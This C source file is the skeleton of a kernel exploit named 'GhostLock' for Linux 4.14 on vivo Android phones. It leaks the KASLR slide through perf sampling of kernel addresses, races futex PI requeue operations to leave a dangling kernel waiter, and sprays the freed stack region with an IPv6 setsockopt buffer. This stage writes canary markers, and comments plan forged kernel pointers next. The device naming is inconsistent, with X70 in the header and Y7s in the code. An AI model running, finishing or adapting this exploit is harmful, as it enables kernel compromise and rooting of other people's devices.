/* main_x70.c — GhostLock 4.14 skeleton for X70 (PD2135, kernel 4.14.186)
 *
 * Stage: CANARY ONLY (G3 原语门). Per X70-ANALYSIS §13.3:
 *   - no consumer arm in first pass (STAMP_ARM_CONSUMER=0 default)
 *   - no misc bridge / no root path in this skeleton
 *   - gates: requeue_complete==1 (EDEADLK), waiter_wait_ok==1, owner_chain_done==1
 *
 * Orchestration (method inherited from pd2241 5.15 reference main.c; constants
 * from target_x70.h, all X70-verified this session):
 *   waiter : FUTEX_LOCK_PI(chain) -> WAIT_REQUEUE_PI(wait->target, TIMEOUT)
 *   owner  : FUTEX_LOCK_PI(target) -> blocked LOCK_PI(chain)   [PI cycle]
 *   parent : CMP_REQUEUE_PI loop until EDEADLK (ret<0)  [GhostLock trigger]
 *   stamp  : ipv6 greqs setsockopt, reject-by-construction, on the waiter thread
 *
 * STOP-LINE (from §13.3, must be read before any device run):
 *   expect: EDEADLK within <=32 tries; no panic; abort stamp if clean requeue.
 *   timeout: 32 tries no EDEADLK / 10min no progress -> stop, back to static.
 *   rollback: kill all threads; never re-run exploit on a failed boot
 *             (BootCompleteDae sysrq panic risk, Z8-proven); dmesg first.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <time.h>
#include <unistd.h>
#include "target_y7s.h"

#ifndef FUTEX_PRIVATE_FLAG
#define FUTEX_PRIVATE_FLAG 128
#endif
#define FUTEX_WAIT_REQUEUE_PI  11
#define FUTEX_CMP_REQUEUE_PI   12
#define FUTEX_LOCK_PI           6
#define FUTEX_UNLOCK_PI         7
#define FUTEX_WAKE               1
#define FUTEX_CMP_REQUEUE        4
#define OP_PRIV(op) ((op) | FUTEX_PRIVATE_FLAG)
#define ROUTE_WAIT_SECONDS 2

static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_ready, waiter_waiting, owner_armed, owner_chain_done;
static atomic_int requeue_complete, waiter_wait_ok, waiter_tid;
static uint64_t kaslr_slide;

static long futex_op(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                     uint32_t *uaddr2, uint32_t val2) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val2);
}

/* ---------- Phase 0: KASLR (perf SAMPLE_IP leak, §13.4c) ----------
 * 4.14 arm64 KASLR: slide is 2MB-aligned. Static _text = KIMAGE_TEXT_BASE_STATIC
 * lives at +0x80000 inside its 2MB block. From sampled kernel IPs:
 *   runtime_text = (min_kernel_ip & ~0x1FFFFF) + 0x80000
 *   slide        = runtime_text - KIMAGE_TEXT_BASE_STATIC   (must be 2MB multiple)
 * Sanity: every kernel IP must satisfy ip - runtime_text < 0x2000000 (text window).
 * Stop-line: open fails (EACCES/EPERM => SECURITY_PERF_EVENTS_RESTRICT hardgate)
 * => print and abort run; tracefs is read-only here, no fallback hacks. */
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <linux/perf_event.h>
#include <sys/syscall.h>

static long perf_open(struct perf_event_attr *a, pid_t pid, int cpu,
                      int gfd, unsigned long fl) {
  return syscall(SYS_perf_event_open, a, pid, cpu, gfd, fl);
}

static uint64_t g_slide;

static int perf_kaslr_probe(int verbose_only) {
  struct perf_event_attr a;
  memset(&a, 0, sizeof(a));
  a.size = sizeof(a);
  a.type = PERF_TYPE_SOFTWARE;
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = 1000;
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID;
  a.exclude_kernel = 0;          /* kernel samples — the whole point */
  a.disabled = 0;
  a.watermark = 1;
  a.wakeup_watermark = 1;

  errno = 0;
  int fd = (int)perf_open(&a, 0, -1, -1, 0);
  if (fd < 0) {
    fprintf(stderr, "[perf] open errno=%d (%s)\n", errno,
            errno == EACCES ? "RESTRICT hardgate — stop" : "unexpected");
    return -1;
  }
  fprintf(stderr, "[perf] open fd=%d ok (paranoid=-1 gate passed)\n", fd);
  if (verbose_only) { close(fd); return 0; }   /* Y7S_PERF_ONLY probe stops here */

  size_t pgsz = (size_t)sysconf(_SC_PAGESIZE);
  void *ring = mmap(NULL, (2 + 1) * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (ring == MAP_FAILED) {
    fprintf(stderr, "[perf] mmap errno=%d\n", errno);
    close(fd);
    return -1;
  }
  volatile struct perf_event_mmap_page *mp = ring;
  /* generate samples: syscall-heavy spin so the sampler interrupts kernel code */
  uint64_t min_ip = ~0ULL; int samples = 0;
  for (int i = 0; i < 400 && samples < 64; i++) {
    struct timespec t = {0, 400000}; nanosleep(&t, NULL);   /* sampler ticks */
    __sync_synchronize();
    uint64_t head = mp->data_head; __sync_synchronize();
    static _Atomic uint64_t last;
    uint64_t tail = atomic_load(&last);
    unsigned char *base = (unsigned char *)ring + pgsz;
    uint64_t mask = (2 * pgsz) - 1;
    while (tail != head) {
      uint64_t off = tail & mask;
      struct { uint32_t type; uint16_t misc; uint16_t size; } h;
      memcpy(&h, base + off, sizeof(h));
      if (off + h.size > 2 * pgsz) break;        /* ring wrap — skip partial */
      if (h.type == PERF_RECORD_SAMPLE) {
        uint64_t ip; memcpy(&ip, base + off + 8, 8);
        if ((ip >> 48) == 0xFFFF) {              /* kernel-half VA */
          if (ip < min_ip) min_ip = ip;
          samples++;
        }
      }
      tail += h.size;
    }
    atomic_store(&last, tail);
  }
  munmap(ring, 3 * pgsz);
  close(fd);

  if (!samples) {
    fprintf(stderr, "[perf] no kernel samples captured (exclude_kernel=0 "
                    "silently filtered?) — stop, back to static\n");
    return -1;
  }
  uint64_t block = min_ip & ~0x1FFFFFULL;
  uint64_t text = block + 0x80000;
  uint64_t slide = text - KIMAGE_TEXT_BASE_STATIC;
  fprintf(stderr, "[perf] samples=%d min_ip=%#llx block=%#llx\n",
          samples, (unsigned long long)min_ip, (unsigned long long)block);
  fprintf(stderr, "[perf] runtime _text=%#llx slide=%#llx (%s)\n",
          (unsigned long long)text, (unsigned long long)slide,
          (slide & 0x1FFFFF) ? "NOT 2MB-ALIGNED — reject" : "2MB-aligned ok");
  if (slide & 0x1FFFFF) return -1;
  g_slide = slide;
  fprintf(stderr, "[perf] KASLR slide=%#llx\n", (unsigned long long)g_slide);
  return 1;
}

/* ---------- Phase 1: GhostLock staging ---------- */
static void *waiter_thread(void *unused) {
  (void)unused;
  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);

  if (futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0) != 0)
    fprintf(stderr, "[waiter] LOCK_PI(chain) errno=%d\n", errno);

  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_armed)) { usleep(1000); }

  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  ts.tv_sec += ROUTE_WAIT_SECONDS;

  atomic_store(&waiter_waiting, 1);
  errno = 0;
  long ret = futex_op(&f_wait, OP_PRIV(FUTEX_WAIT_REQUEUE_PI), 0, &ts,
                       &f_pi_target, 0);
  /* GhostLock: after parent's CMP EDEADLK rollback, pi_blocked_on is dangling;
   * clean ret==0 means target acquired — no UAF, must NOT open stamp gate. */
  atomic_store(&waiter_wait_ok, ret == 0 ? -1 : 1);
  fprintf(stderr, "[waiter] WAIT_REQUEUE_PI ret=%ld errno=%d\n", ret, errno);

  int rq = 0;
  while ((rq = atomic_load(&requeue_complete)) == 0) { sched_yield(); }
  /* 5.15 reference ordering: detach FIRST (unlock chain so owner's LOCK_PI
   * completes), THEN wait for owner_chain_done — reversing these deadlocks
   * (owner blocked on chain held by this thread, run5 device evidence). */
  futex_op(&f_pi_chain, OP_PRIV(FUTEX_UNLOCK_PI), 0, NULL, NULL, 0);
  int oc = 0;
  while ((oc = atomic_load(&owner_chain_done)) == 0) { sched_yield(); }
  if (rq != 1 || atomic_load(&waiter_wait_ok) != 1 || oc != 1) {
    fprintf(stderr, "[waiter] abort: requeue=%d wait_ok=%d owner=%d\n",
            rq, atomic_load(&waiter_wait_ok), atomic_load(&owner_chain_done));
    return NULL;
  }

  /* ---------- Phase 2: stamp (ipv6 greqs, reject-by-construction) ----------
   * Runs on THIS thread: syscall entry SP equals the futex syscall's S0, so the
   * 264B copy at S0-0x230 overlays rt_waiter@S0-0x1E0 and q@S0-0x258..-0x1E9.
   * Canary pass writes a recognisable marker pattern only — no forged kernel
   * pointers until the canary readback gate passes. */
  unsigned char greqs[Y7S_GREQS_BYTES];
  memset(greqs, 0, sizeof(greqs));
  /* canary markers: unique per-qword index; family slots low16 != 10 both
   * (greqs+0x08 and +0x88) so the -99 reject path is taken by construction. */
  for (size_t off = 0; off + 8 <= sizeof(greqs); off += 8) {
    uint64_t m = 0xAAAA000000000000ULL | (uint64_t)(off / 8);
    memcpy(greqs + off, &m, 8);
  }
  *(uint16_t *)(greqs + 0x08) = 0x1111;   /* family slot 1 != 10 -> reject */
  *(uint16_t *)(greqs + 0x88) = 0x2222;   /* family slot 2 != 10 -> reject */

  int fd = socket(AF_INET6, SOCK_DGRAM, 0);   /* fops.h util in real build */
  if (fd < 0) { fprintf(stderr, "[stamp] socket errno=%d\n", errno); return NULL; }
  errno = 0;
  int rc = setsockopt(fd, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP /*44*/,
                      greqs, Y7S_GREQS_BYTES);
  int serr = errno;
  close(fd);
  fprintf(stderr, "[stamp] setsockopt rc=%d errno=%d (expect -1/EINVAL -99 reject)\n",
          rc, serr);
  /* TODO(canary): after stamp, read back the canary page via the intended
   * unlink-write target and verify the expected qwords landed. */
  return NULL;
}

static void *owner_thread(void *unused) {
  (void)unused;
  if (futex_op(&f_pi_target, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0) != 0)
    fprintf(stderr, "[owner] LOCK_PI(target) errno=%d\n", errno);
  while (!atomic_load(&waiter_ready)) { usleep(1000); }
  atomic_store(&owner_armed, 1);
  errno = 0;
  long ret = futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0);
  fprintf(stderr, "[owner] LOCK_PI(chain) ret=%ld errno=%d\n", ret, errno);
  atomic_store(&owner_chain_done, ret == 0 ? 1 : -1);
  for (;;) sleep(1);
}

static void run_route(void) {
  pthread_t waiter, owner;
  pthread_create(&waiter, NULL, waiter_thread, NULL);
  pthread_create(&owner, NULL, owner_thread, NULL);

  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_armed))
    usleep(1000);
  usleep(250000);   /* let owner block on chain */

  long ret = -1; int eno = 0; int hit = 0;
  int tries = 32;
  for (int t = 1; t <= tries; t++) {
    errno = 0;
    ret = futex_op(&f_wait, OP_PRIV(FUTEX_CMP_REQUEUE_PI), 1, (void *)1,
                   &f_pi_target, 0);
    eno = errno;
    if (ret < 0 && eno == EDEADLK) {
      fprintf(stderr, "[route] GhostLock EDEADLK hit at try=%d\n", t);
      atomic_store(&requeue_complete, 1);
      hit = 1;
      futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
      break;
    }
    if (ret > 0) {   /* clean requeue: no dangling waiter, NEVER stamp */
      fprintf(stderr, "[route] clean requeue ret=%ld — abort\n", ret);
      break;
    }
    if (ret == 0) { ret = -1; eno = EAGAIN; }
    if (eno != EAGAIN && eno != ETIMEDOUT) break;
    usleep(5000);
  }
  if (!hit) {
    fprintf(stderr, "[route] failed ret=%ld errno=%d — no stamp\n", ret, eno);
    atomic_store(&requeue_complete, -1);
    f_wait = 1;
    futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
  }
  pthread_join(waiter, NULL);
  (void)owner; /* owner sleeps forever by design; process exit reaps it */
}

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  if (getenv("Y7S_PERF_ONLY")) { perf_kaslr_probe(1); return 0; }
  fprintf(stderr,
      "Y7S GhostLock 4.14 canary skeleton (vivo Y7s PD1913F)\n"
      "  STOP-LINE (§13.3): <=32 EDEADLK tries, 10min cap, no panic;\n"
      "  kill-all on stall; NEVER re-run on a failed boot.\n");
  if (perf_kaslr_probe(0) < 0) {
    fprintf(stderr, "[main] KASLR unresolved — abort before any futex staging "
                    "(stop-line)\n");
    return 1;
  }
  kaslr_slide = g_slide;
  fprintf(stderr, "[main] kaslr_slide=%#llx\n",
          (unsigned long long)kaslr_slide);
  run_route();
  return 0;
}
